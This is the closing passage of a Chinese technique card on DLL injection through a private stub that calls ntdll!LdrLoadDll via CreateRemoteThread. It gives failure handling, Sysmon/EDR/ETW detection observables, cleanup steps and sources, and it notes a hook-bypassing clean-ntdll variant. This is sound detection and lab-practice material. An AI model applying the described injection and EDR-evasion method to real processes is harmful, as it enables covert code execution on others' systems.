| `VirtualAllocEx`/`WriteProcessMemory`/`VirtualProtectEx`/`CreateRemoteThread` 被拒或失败 | 权限拒绝退出 4，其他失败退出 2；已分配的远端页由 `RemoteRegionGuard` 或函数内回滚释放 | 4 或 2 | `E_PERM` / `E_INTERNAL`（`fatal`，必要时 `cleanup.warn`） |
| `VirtualFreeEx` 失败（目标已退出/页面不可访问） | 记 `cleanup.warn`，保留主结果退出码，不覆盖加载成功/失败状态 | 随主结果 | `cleanup.warn`（WARN） |
| 正式运行缺显式 PID 或 DLL；DLL 路径非本机绝对/含 `..`/非 `.dll`/超 260 字符；参数非法 | 配置阶段拒绝，不打开目标进程 | 1 | `E_ARG`（`fatal`） |
| 显式 `--config`/`CSKF_CONFIG` 不存在或读取被拒 | 不进入合并，直接退出 | 1 或 4 | `E_ARG` / `E_PERM` |
| JSON 语法错误、BOM、非 UTF-8、重复键、顶层非对象、空文件、超 1 MiB、尾随内容 | 文件层拒绝 | 3 | `E_JSON` |

## 对应检测观测

以下观测点按库内 [进程注入家族检测映射](../../../检测响应/内存与执行环境/进程注入家族/检测映射.md)、[进程注入家族机制与源码拆解](../../../检测响应/内存与执行环境/进程注入家族/机制与源码拆解.md)、[T1055 进程注入子技术对照与关键命令注释](../../../检测响应/内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md) 与 [Sysmon 日志采集 README](../../../检测响应/Sysmon日志采集/README.md) 整理；本卡为静态撰写与文档核对，**未编译、未运行、未采集实机事件**，证据状态为 `文档核对`，事件号与字段名以目标 Windows 版本 manifest 为准，规则名与阈值**写卡时回填**。

- **Sysmon 7（ImageLoad，DLL 加载的直接证据）**：成功路径中目标进程首次映射 `<INJECT_DLL>` 会产生 Sysmon 7，字段 `Image`（目标进程映像）、`ImageLoaded`（测试 DLL 全路径，或 KnownDLLs 重定向后的系统 DLL 路径）、`Signed`、`Signature`、`Hashes`、`User` 等。自备测试 DLL 通常无签名，`Signed=false` 是配合异常调用栈的强关联信号；若 Sysmon 配置按 `ImageLoaded` 过滤系统目录或已签名模块，需确认测试 DLL 未被排除。注意负向信号：目标已加载同名同路径模块时 `LdrLoadDll` 只增加引用计数、不产生新的 `ImageLoad`；参数位写错（`--stub-layout row`）、`STATUS_DLL_NOT_FOUND` 或 `STATUS_DLL_INIT_FAILED` 也不会产生 `ImageLoad`，不能凭「无 Sysmon 7」判无注入行为。字段与配置见 [Sysmon 日志采集 README](../../../检测响应/Sysmon日志采集/README.md)、[Windows 日志分析](../../../检测响应/Windows日志分析/README.md)；周边规则方向见 [Sigma 规则 README](../../../检测响应/Sigma规则/README.md) 与 [YARA 文件规则 README](../../../检测响应/YARA文件规则/README.md)。
- **Sysmon 8（CreateRemoteThread，远线程起点在私有桩）**：本机制最直接的线程特征。`CreateRemoteThread` 的 `StartAddress` 指向目标内 `VirtualAllocEx` 分配的私有页（`remoteBase + 0x1000`），该地址不落在任何已加载模块中，Sysmon 8 的 `StartModule`/`StartFunction` 通常为空或 `-`，`StartAddress` 为十六进制地址；`SourceImage` 为控制端程序、`TargetImage` 为自建靶进程、`SourceProcessId`/`TargetProcessId` 成对出现。与 R-C2X-14 的 `LoadLibraryW` 起点（`StartModule=kernel32.dll`、`StartFunction=LoadLibraryW`）相比，这里的起点为匿名私有可执行页，可据此区分。`--stub-layout row`、栈失配崩溃等失败分支同样已创建远线程，Sysmon 8 仍会出现；误报来自调试器、JIT、热补丁与合法注入型工具，需结合 `SourceImage` 画像、目标内私有页与随后的内存读取/加载事件关联。对应规则名与阈值**写卡时回填**。
- **Sysmon 10（ProcessAccess，访问掩码组合）**：预检 `OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION)` 产生一条 `GrantedAccess=0x1000` 的 `ProcessAccess`，主句柄 `OpenProcess(0x3A)` 产生一条 `GrantedAccess` 含 `PROCESS_CREATE_THREAD(0x2)|PROCESS_VM_OPERATION(0x8)|PROCESS_VM_WRITE(0x20)|PROCESS_VM_READ(0x10) = 0x3A` 的事件；同一 `SourceImage` 对同一 `TargetImage` 短时间先 `0x1000` 后 `0x3A` 的成对形态可作为「先探后注」关联线索。`CallTrace` 中可出现 `kernel32!OpenProcess`/`ntdll!NtOpenProcess` 调用帧（以目标 Sysmon 版本与栈回溯能力为准）；安全日志 4688 与控制端命令行可作旁证。单看 `0x3A` 不能区分本机制与 `LoadLibraryW` 远线程加载，需与 Sysmon 8 的起点字段、Sysmon 7 的 `ImageLoaded` 与 EDR 调用栈组合。对应规则名与阈值**写卡时回填**。
- **EDR 的 `LdrLoadDll` 调用栈异常**：EDR 在 `ntdll!LdrLoadDll` 的用户态钩子、ETW 用户态供应器或内核回调中观察加载调用时，正常 `LoadLibraryW`/`LoadLibraryExW` 路径的调用栈会包含 `kernel32!LoadLibraryW` 或 `kernelbase!LoadLibrary*` → `ntdll!LdrLoadDll` 的模块帧；本机制的调用来源是目标内匿名私有页（`remoteBase + 0x1000` 的桩），栈回溯在 `ntdll!LdrLoadDll` 之下缺少 `kernel32` 加载器 API 帧、返回地址落在无模块归属的私有可执行页，且该调用发生在刚创建的远线程上。检测重点是「`LdrLoadDll` 被非映像代码直接调用」而非 `LdrLoadDll` 本身；误报来自自带加载器的运行时、插件宿主、合法注入工具与 `LdrLoadDll` 内部再入调用，需要结合私有页归属与线程创建事件判断。若目标侧 `LdrLoadDll` 已被安全产品钩子改写，钩子本身会产生该异常栈；若使用 R-C2X-35 的干净副本方案，调用将绕开原 `ntdll` 入口钩子，改由映射视图/内存特征方向覆盖。对应规则名与阈值**写卡时回填**。
- **ETW-TI 与内存/线程遥测**：`Microsoft-Windows-Threat-Intelligence` 在支持的 build 上记录 `NtAllocateVirtualMemory`（目标内两页 RW）、`NtWriteVirtualMemory`（参数页与桩写入）、`NtProtectVirtualMemory`（第 1 页 `RW(0x04)→RX(0x20)`）、`NtCreateThreadEx`（`BaseAddress` 为私有桩页）与 `NtReadVirtualMemory`（读 `outSlot`），字段随 build 变化，需 Anti-Malware PPL/LightProtection 消费者权限；`Microsoft-Windows-Kernel-Process` 可见目标进程新增的短生命周期线程。内存侧：目标内出现一页 `PAGE_READWRITE` 私有页（含 `UNICODE_STRING` 与 UTF-16 `<INJECT_DLL>` 路径，扫描可读出字符串）紧邻一页 `PAGE_EXECUTE_READ` 私有页（含 `mov rax, imm64; call rax` 短桩），两页无模块归属；`--keep-remote` 或超时分支保留这些页供 `VirtualQueryEx`/pe-sieve 类扫描复核，正常路径在远线程结束后释放。误报来自 JIT、脚本引擎与合法动态代码生成，判定重点是「刚分配 + 私有 RW 含路径 + 私有 RX 短桩 + 远线程起点指向该 RX 页」的时间线组合。对应规则名与阈值**写卡时回填**。
- **路径与 KnownDLLs 侧证**：Sysmon 7 的 `ImageLoaded` 与目标 PEB 模块列表中的映像路径可用于核对是否按全路径加载了自备测试 DLL。若测试 DLL 基础名与 KnownDLLs 条目相同（如系统 DLL 名），加载器会从 `\KnownDlls` 解析，实际路径与 `<INJECT_DLL>` 不一致；若目标已有同路径模块，`LdrLoadDll` 返回既有句柄而无新 `ImageLoad`。可结合 `Get-Process -Module`、Process Explorer/System Informer 或调试器在目标侧核对模块基址与 `outSlot` 句柄值。
- **ATT&CK 回填**：`T1055.001`（Process Injection: Dynamic-link Library Injection，<https://attack.mitre.org/techniques/T1055/001/>；父技术 `T1055`；本卡以私有桩调用 `ntdll!LdrLoadDll` 将 DLL 映射进目标，不经过 `LoadLibraryW` 入口）。库内对照见 [T1055 进程注入子技术对照与关键命令注释](../../../检测响应/内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md)、[进程注入家族检测映射](../../../检测响应/内存与执行环境/进程注入家族/检测映射.md) 与 [CreateRemoteThread 远程线程加载 DLL](../../../检测响应/免杀与终端规避/代码卡/注入/CreateRemoteThread加载DLL.md)；本卡专属检测规则映射条目与具体规则名**写卡时回填**。

## 清理与回滚

- 程序内正常清理：`RemoteRegionGuard` 在远线程确认结束（`WaitForSingleObject` 返回 `WAIT_OBJECT_0`）且未指定 `--keep-remote` 时调用 `VirtualFreeEx(hProc, remoteBase, 0, MEM_RELEASE)` 释放两页远端分配并记 `cleanup.freed`；`ProcGuard` 随后关闭进程句柄，线程句柄在 `spawnAndCollect` 内所有分支关闭；参数页写入、桩保护等中途失败由函数内回滚或 `RemoteRegionGuard` 释放。
- 异常/超时回滚：`WaitForSingleObject` 超时或等待失败时 `region.maybeInUse = true`，守卫只关闭本端句柄、**不释放**远端页以免释放可能仍在执行的桩或仍被读取的参数页（日志 `cleanup.keep: thread state unresolved`）；`--keep-remote` 在成功或失败后均保留远端页供取证。以上两种情况以结束自建靶进程或恢复隔离测试虚拟机快照作为最终回滚，不手工改写系统 DLL 或第三方进程内存。
- 已加载 DLL 的清除：远端加载成功后测试 DLL 以 `MEM_IMAGE` 模块留在目标地址空间，本卡不调用 `FreeLibrary`/`LdrUnloadDll`（远程卸载与回滚流程由 R-C2X-162「注入清理与回滚」另行覆盖）；演练结束应结束自建测试靶进程或恢复快照，重新启动靶进程确认模块列表不含测试 DLL。
- 靶场环境复验：检查 `stderr` 最后一条为 `done`/`load.ok`/`load.fail`/`fatal` 或预期 WARN；确认正常路径出现 `cleanup.freed` 且无 `cleanup.warn`；若使用 `--keep-remote` 或发生超时，结束自建靶进程后用只读 `VirtualQueryEx` 或 Process Explorer 核对无残留远线程与私有可执行页；若采集了 Sysmon/ETW，核对事件时间线（`0x1000` 与 `0x3A` 的 ProcessAccess、Sysmon 8 起点、Sysmon 7 ImageLoad、ETW-TI 保护翻转）与日志阶段一致。
- 删除测试产物：删除编译产生的 `LdrLoadDll反射调用注入.exe`、`.obj`、临时 `cskf.json`、重定向的 `stderr` 日志、自备测试 DLL 的临时副本（保留唯一原件或按自备来源决定）以及采集到的 `.etl`/`.evtx` 副本；核对仓库中只保留本卡 Markdown，无二进制、日志、配置或真实凭据残留。
- 恢复环境设置：清除测试 shell 中临时设置的 `CSKF_CONFIG`、`CSKF_TARGET_PID`、`CSKF_INJECT_DLL`、`CSKF_LOG_LEVEL`（PowerShell `Remove-Item Env:CSKF_*`；Bash `unset CSKF_CONFIG CSKF_TARGET_PID CSKF_INJECT_DLL CSKF_LOG_LEVEL`）；若为采集临时启用 ETW 会话、Sysmon 配置或 Analytic 通道，用备份配置恢复并停掉自建会话、删除采集副本；复验 `Get-ChildItem Env:CSKF_*` 为空且事件采集配置与测试前一致。

## 来源与许可

### 库内文件

- [数据契约](../../../../项目文档/数据契约.md)（卡头、代码单元、收尾四节与写入边界）、[写作规范](../../../../项目文档/写作规范.md)（写法与详尽注释要求）。
- [代码卡组装公共约定](../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02：占位符、四层注入、JSON Lines 字段、退出码 0–4 与依赖基线）、[RED-C2X-HANDOFF.md](../../../../RED-C2X-HANDOFF.md)（R-C2X-160 需求行与交付约定）、[控制通道与远程任务代码卡 README](README.md)（本次按限制只写卡文件，未改 README 与交接表）。
- [进程注入家族检测映射](../../../检测响应/内存与执行环境/进程注入家族/检测映射.md)、[进程注入家族机制与源码拆解](../../../检测响应/内存与执行环境/进程注入家族/机制与源码拆解.md)、[T1055 进程注入子技术对照与关键命令注释](../../../检测响应/内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md)：DLL 注入与远程线程行、Sysmon 7/8/10 字段方向与 ATT&CK 子技术对照。
- [ntdll 重映射解除用户态钩子](../../../检测响应/免杀与终端规避/代码卡/规避/hook/ntdll重映射解除钩子.md)（R-C2X-35：干净副本思路与钩子探查限制）、[CreateRemoteThread 远程线程加载 DLL](../../../检测响应/免杀与终端规避/代码卡/注入/CreateRemoteThread加载DLL.md)（R-C2X-14：`LoadLibraryW` 起点对照）、[反射式DLL加载](../../../检测响应/免杀与终端规避/代码卡/注入/反射式DLL加载.md)（与内存反射加载的区别）。
- [Sysmon 日志采集 README](../../../检测响应/Sysmon日志采集/README.md)、[Windows 日志分析](../../../检测响应/Windows日志分析/README.md)、[Sigma 规则 README](../../../检测响应/Sigma规则/README.md)、[YARA 文件规则 README](../../../检测响应/YARA文件规则/README.md)：事件字段、日志前提与规则方向；[来源说明：进程注入家族](../../../参考资料/来源说明/红队与对抗/进程注入家族.md)、[来源说明：用户态钩子与解除](../../../参考资料/来源说明/红队与对抗/用户态钩子与解除.md)：机制出处、许可与静态阅读范围。

### 官方文档与上游出处（取得日期 2026-12-23）

| 标题 | 发布者 | 原始地址 | 版本 | 许可 |
| --- | --- | --- | --- | --- |
| CreateRemoteThread function / VirtualAllocEx / WriteProcessMemory / VirtualProtectEx / ReadProcessMemory | Microsoft（Win32 API 文档） | <https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-createremotethread> ；<https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualallocex> ；<https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-writeprocessmemory> ；<https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualprotectex> ；<https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-readprocessmemory> | 页面版本以官方站点当前版本为准；权限要求、内存保护常量与远线程入口语义按该文档核对 | 文档 CC BY 4.0 |
| x64 calling convention（寄存器参数位、影子空间与栈对齐） | Microsoft（C++ 文档） | <https://learn.microsoft.com/en-us/cpp/build/x64-calling-convention> | 页面版本以官方站点当前版本为准；`rcx/rdx/r8/r9` 前四个整数参数、32 字节影子空间与 16 字节栈对齐按该文档核对 | 文档 CC BY 4.0 |
| IsWow64Process2 function / QueryFullProcessImageNameW function | Microsoft（Win32 API 文档） | <https://learn.microsoft.com/en-us/windows/win32/api/wow64apiset/nf-wow64apiset-iswow64process2> ；<https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-queryfullprocessimagenamew> | 页面版本以官方站点当前版本为准；`processMachine`/`nativeMachine` 语义与 `PROCESS_QUERY_LIMITED_INFORMATION` 要求按该文档核对 | 文档 CC BY 4.0 |
| Dynamic-Link Library Search Order / KnownDLLs | Microsoft（Win32 DLL 文档） | <https://learn.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order> | 页面版本以官方站点当前版本为准；全路径加载、搜索顺序、DLL 重定向与 KnownDLLs 替换规则按该文档核对 | 文档 CC BY 4.0 |
| Sysmon（Event ID 7 ImageLoad / 8 CreateRemoteThread / 10 ProcessAccess） | Microsoft（Sysinternals） | <https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon> | 页面版本以官方站点当前版本为准；事件字段名与过滤配置以目标 Sysmon 版本 manifest 为准 | Sysinternals 许可（按官方页面） |
| Windows SDK / MSVC 工具集下载与版本说明 | Microsoft | <https://learn.microsoft.com/en-us/windows/apps/windows-sdk/downloads> ；<https://visualstudio.microsoft.com/vs/> | Windows SDK 10.0.22621；MSVC 19.3x（按 D02 第 8 节基线，实际版本以卡内 `cl` 输出为准） | 官方文档与工具许可见对应页面 |
| MITRE ATT&CK：T1055 / T1055.001 | The MITRE Corporation | <https://attack.mitre.org/techniques/T1055/> ；<https://attack.mitre.org/techniques/T1055/001/> | 页面版本以官方站点为准；Process Injection 与 Dynamic-link Library Injection 定义 | CC BY-SA 4.0（编号与名称仅作出处标注） |

`LdrLoadDll` 为 `ntdll.dll` 未公开导出，微软 SDK 文档没有正式函数页；本卡签名 `NTSTATUS LdrLoadDll(PWCHAR PathToFile, ULONG Flags, PUNICODE_STRING ModuleFileName, PHANDLE ModuleHandle)` 按需求行、社区头文件（phnt）与库内 [进程注入家族机制与源码拆解](../../../检测响应/内存与执行环境/进程注入家族/机制与源码拆解.md) 核对，具体行为随 Windows 版本与加载器实现变化。本卡未复制第三方源码，机器码桩由 C++ 字节发射函数按 x64 编码规则自行生成。

### 许可

本文与所附 C++17 源码为项目原创内容，采用 MIT 许可（项目补写）。文中引用的 Microsoft 产品名称、API 名称、事件编号、GUID、MITRE ATT&CK 编号与 URL 归各自发布方所有，仅作出处标注与事实核对；文中不包含真实 C2 地址、公网 IP、令牌、凭据、密钥与真实恶意代码，示例路径、PID、时间戳、地址与句柄均为占位或虚构值。

取得日期：2026-12-23。




